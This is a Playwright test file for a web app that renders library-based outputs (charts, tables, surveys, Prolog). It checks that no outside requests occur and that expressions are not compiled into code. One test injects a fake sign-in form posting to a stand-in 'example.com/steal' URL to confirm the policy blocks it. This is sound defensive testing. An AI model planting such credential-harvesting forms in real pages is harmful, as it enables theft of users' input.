import {expect, test} from '@playwright/test';
import {TestRecipe, with_d_test_elements} from "./utils.js";

/* Operations showing the output with a library: its stylesheet is served with the app, not by another site. */
test.describe("Libraries", () => {
    let recipe;
    let external: string[];

    test.beforeEach(async ({ page }) => {
        external = [];
        await page.route(url => url.hostname !== 'localhost', route => {
            external.push(route.request().url());
            return route.abort();
        });
        recipe = await TestRecipe.create(page);
    });

    async function show(operation: string, predicate: string, configuration: string) {
        await recipe.input(`${predicate}("${btoa(configuration)}").`);
        await recipe.ingredient(operation);
    }

    test("TreeSpider", async ({ page }) => {
        await show('TreeSpider', '__tree__', `{tree_data: [{id: "1", name: "Root", role: "R", location: "X"},
            {id: "2", parentId: "1", name: "Child", role: "C", location: "Y"}], tree_type: "cellar", width: "100%"}`);
        await expect(page.getByText('Child').first()).toBeVisible({ timeout: 15000 });
        expect(await page.evaluate(() => getComputedStyle(document.documentElement).getPropertyValue('--ts-root-el-bg-image'))).not.toBe('');
        // its font is served by the app: no connection to Google (<link rel="preconnect"> is not a request)
        await expect(page.locator('link[href*="fonts.g"]')).toHaveCount(0);
        expect(await page.evaluate(async () => (await document.fonts.load('16px Lato')).length)).toBeGreaterThan(0);
        expect(external).toEqual([]);
    });

    test("Tabulator", async ({ page }) => {
        await show('Tabulator', '__tab__', '{data: [{id: 1, name: "Bob"}], columns: [{title: "Name", field: "name"}]}');
        await expect(page.locator('.tabulator-cell', { hasText: 'Bob' })).toBeVisible({ timeout: 15000 });
        await expect(page.locator('.tabulator')).toHaveCSS('position', 'relative');
        await expect(page.locator('.tabulator')).toHaveCSS('background-color', 'rgb(136, 136, 136)');
        expect(external).toEqual([]);
    });

    // something is drawn in the canvas (not a blank one)
    async function expect_drawing(page, selector: string) {
        await expect(page.locator(selector).first()).toBeVisible({ timeout: 15000 });
        await expect.poll(() => page.locator(selector).first().evaluate((canvas: HTMLCanvasElement) =>
            canvas.getContext('2d').getImageData(0, 0, canvas.width, canvas.height).data.some(value => value !== 0)
        ), { timeout: 10000 }).toBe(true);
    }

    test("Vega", async ({ page }) => {
        await show('Vega', '__chart__', `{width: 200, height: 100, data: [{name: "t", values: [{x: "A", y: 28}, {x: "B", y: 55}]}],
            scales: [{name: "x", type: "band", domain: {data: "t", field: "x"}, range: "width"}, {name: "y", domain: {data: "t", field: "y"}, range: "height"}],
            axes: [{orient: "bottom", scale: "x"}, {orient: "left", scale: "y"}],
            marks: [{type: "rect", from: {data: "t"}, encode: {enter: {x: {scale: "x", field: "x"}, width: {scale: "x", band: 1}, y: {scale: "y", field: "y"}, y2: {scale: "y", value: 0}, fill: {value: "steelblue"}}}}]}`);
        await expect(page.locator('.mark-rect path[fill="steelblue"]')).toHaveCount(2, { timeout: 15000 });
        expect(external).toEqual([]);
    });

    test("Vega does not make code of the expressions of a recipe", async ({ page }) => {
        await page.evaluate(() => {
            const made: string[] = (window as any).made = [];
            window.Function = new Proxy(window.Function, {
                apply: (target, self, args) => { made.push(String(args.at(-1))); return Reflect.apply(target, self, args); },
                construct: (target, args) => { made.push(String(args.at(-1))); return Reflect.construct(target, args); },
            });
        });
        await show('Vega', '__chart__', `{width: 200, height: 100, signals: [{name: "size", update: "width / 4 + 10"}],
            data: [{name: "t", values: [{x: 1}, {x: 2}], transform: [{type: "formula", as: "y", expr: "datum.x * size"}]}],
            marks: [{type: "text", from: {data: "t"}, encode: {enter: {text: {signal: "'value ' + datum.y"}}}}]}`);
        await expect(page.locator('.chart svg').getByText('value 120')).toBeVisible({ timeout: 15000 });
        expect((await page.evaluate(() => (window as any).made)).filter((code: string) => /datum|size/.test(code))).toEqual([]);
    });

    test("a form in the HTML of a recipe sends nothing", async ({ page }) => {
        const form = '<form action="https://example.com/steal"><input name="key" value="typed"><button>Sign in</button></form>';
        await show('Tabulator', '__tab__', JSON.stringify({ data: [{ name: form }], columns: [{ title: 'Name', field: 'name', formatter: 'html' }] }));
        const refused = page.waitForEvent('console', message => /form-action/.test(message.text()));
        const button = page.locator('.tabulator-cell').getByRole('button', { name: 'Sign in' });
        await expect(button).toBeVisible({ timeout: 15000 });
        await button.evaluate((element: HTMLButtonElement) => element.click());     // click() waits for the page that is refused
        await refused;
        expect(external).toEqual([]);
    });

    test("Billboard.js", async ({ page }) => {
        await show('Billboard.js', '__chart__', `{data: {columns: [["data1", 30, 200, 100], ["data2", 130, 100, 140], ["data3", 50, 20, 10]],
            type: "bar", types: {data2: "spline", data3: "area"}}, grid: {y: {show: true}}, regions: [{start: 1}],
            axis: {x: {type: "category", categories: ["one", "two", "three"]}}}`);
        await expect(page.locator('.bb-bars-data1 path')).toHaveCount(3, { timeout: 15000 });
        await expect(page.locator('.bb-line-data2')).toHaveCount(1);
        await expect(page.locator('.bb-area-data3')).toHaveCount(1);
        await expect(page.locator('.bb-ygrid').first()).toBeAttached();
        await expect(page.locator('.bb-region')).toHaveCount(1);
        await expect(page.locator('.bb-axis-x')).toContainText('two');
        await expect(page.locator('.bb-line-data2')).toHaveCSS('fill', 'none');    // its stylesheet
        expect(external).toEqual([]);
    });

    test("Billboard.js: other types of charts", async ({ page }) => {
        for (const [type, selector] of [['pie', '.bb-arc-a'], ['gauge', '.bb-arc-a'], ['radar', '.bb-radars-a, .bb-chart-radar'], ['scatter', '.bb-circles-a']]) {
            await recipe.input(`__chart__("${btoa(`{data: {columns: [["a", 30, 60, 40], ["b", 70, 20, 50]], type: "${type}"}}`)}").`);
            if (type === 'pie') await recipe.ingredient('Billboard.js');
            await expect(page.locator(selector).first(), type).toBeAttached({ timeout: 15000 });
        }
    });

    test("Chart.js", async ({ page }) => {
        await show('Chart.js', '__chart__', '{type: "bar", data: {labels: ["A", "B"], datasets: [{label: "n", data: [12, 19]}]}, options: {animation: false}}');
        await expect_drawing(page, '[data-testid="Operation"] canvas');
        expect(external).toEqual([]);
    });

    test("Fabric.js", async ({ page }) => {
        await show('Fabric.js', '__json__', '{height: 200, objects: [{type: "rect", left: 20, top: 20, width: 100, height: 50, fill: "red"}, {type: "textbox", text: "Hi", left: 150, top: 20}]}');
        await expect_drawing(page, 'canvas.lower-canvas');
        expect(external).toEqual([]);
    });

    test("vis.js", async ({ page }) => {
        await show('@vis.js/Network', '__vis__', '{data: {nodes: [{id: 1, label: "One"}, {id: 2, label: "Two"}], edges: [{from: 1, to: 2}]}, options: {physics: false}}');
        await expect_drawing(page, '.vis-network canvas');

        await recipe.input(`__vis__("${btoa('{items: [{id: 1, content: "Item one", start: "2024-01-01"}, {id: 2, content: "Item two", start: "2024-01-05"}]}')}").`);
        await page.getByTestId('IngredientHeader-menu').click();
        await page.getByTestId('IngredientHeader-remove').click();
        await recipe.ingredient('@vis.js/Timeline');
        await expect(page.locator('.vis-item', { hasText: 'Item two' }).first()).toBeVisible({ timeout: 15000 });

        await recipe.input(`__vis__("${btoa('{items: [{x: "2024-01-01", y: 10}, {x: "2024-01-02", y: 25}, {x: "2024-01-03", y: 5}]}')}").`);
        await page.getByTestId('IngredientHeader-menu').click();
        await page.getByTestId('IngredientHeader-remove').click();
        await recipe.ingredient('@vis.js/Graph2d');
        await expect(page.locator('svg path.vis-graph-group0').first()).toBeAttached({ timeout: 15000 });
        expect(external).toEqual([]);
    });

    test("SurveyJS", async ({ page }) => {
        await show('SurveyJS', '__survey__', `{pages: [{elements: [{type: "text", name: "who", title: "Your name", isRequired: true},
            {type: "radiogroup", name: "color", title: "Color", choices: ["red", "blue"]}]}]}`);
        const survey = page.locator('.survey-container');
        await expect(survey.getByText('Your name')).toBeVisible({ timeout: 15000 });
        await expect(survey.getByRole('button', { name: 'Complete' })).toHaveCount(0);
        await page.getByRole('button', { name: 'OK', exact: true }).click();    // a required answer is missing
        await expect(survey.getByText('Response required')).toBeVisible();
        await survey.getByRole('textbox').fill('Ada');
        await survey.getByRole('textbox').press('Tab');
        await expect(survey.getByText('Response required')).toBeHidden();    // its removal moves what is below
        await survey.getByText('blue').click();
        await page.getByRole('button', { name: 'OK', exact: true }).click();
        await with_d_test_elements(page.getByTestId('OutputPanel-textarea'), async output => {
            await expect(output.locator('.d-test')).toContainText('__output__(', { timeout: 10000 });
            const [, answer] = (await output.locator('.d-test').innerText()).match(/__output__\("([^"]*)"\)/);
            expect(JSON.parse(atob(answer))).toEqual({ who: 'Ada', color: 'blue' });
        });
        expect(external).toEqual([]);
    });

    test("SWI Prolog", async ({ page }) => {
        await recipe.input(`__program__("${btoa('p(1). p(2). q(X) :- p(X), X > 1.')}"). __query__("${btoa('q(X)')}").`);
        await recipe.ingredient('@preview/SWI Prolog');
        await with_d_test_elements(page.getByTestId('OutputPanel-textarea'), async output => {
            await expect(output.locator('.d-test')).toContainText('__answer__(2)', { timeout: 30000 });
        });
    });
});
